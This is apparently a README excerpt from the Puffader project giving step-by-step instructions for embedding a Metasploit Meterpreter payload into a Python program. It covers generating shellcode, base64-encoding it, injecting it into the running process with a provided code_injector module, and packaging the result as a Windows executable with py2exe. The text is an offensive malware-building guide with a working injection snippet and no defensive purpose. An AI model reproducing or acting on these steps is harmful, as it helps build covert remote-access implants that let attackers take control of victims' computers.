1. Generate raw shellcode using metasploit (eg. xr8\x02...).
2. Encode the shellcode to base64 by using [this](https://github.com/xp4xbox/Puffader/blob/master/Meterpreter_Plugin/base64encoder.py).
3. Move the [code_injector module](https://github.com/xp4xbox/Puffader/blob/master/Meterpreter_Plugin/code_injector.py) to same dir as the program.
4. Paste in this code afther the function to prevent multiple instances. Setting b64shellcode to be your encrypted shellcode
```
import code_injector, base64
# base64 shellcode
b64shellcode = ""
shellcode = base64.b64decode(b64shellcode)  # decrypt shellcode
pid = os.getpid()  # get current pid

code_injector.InjectShellCode(pid, shellcode)  # inject the shellcode into the program
```
5. Build program with py2exe using [setup.py](https://github.com/xp4xbox/Puffader/blob/master/Meterpreter_Plugin/setup.py)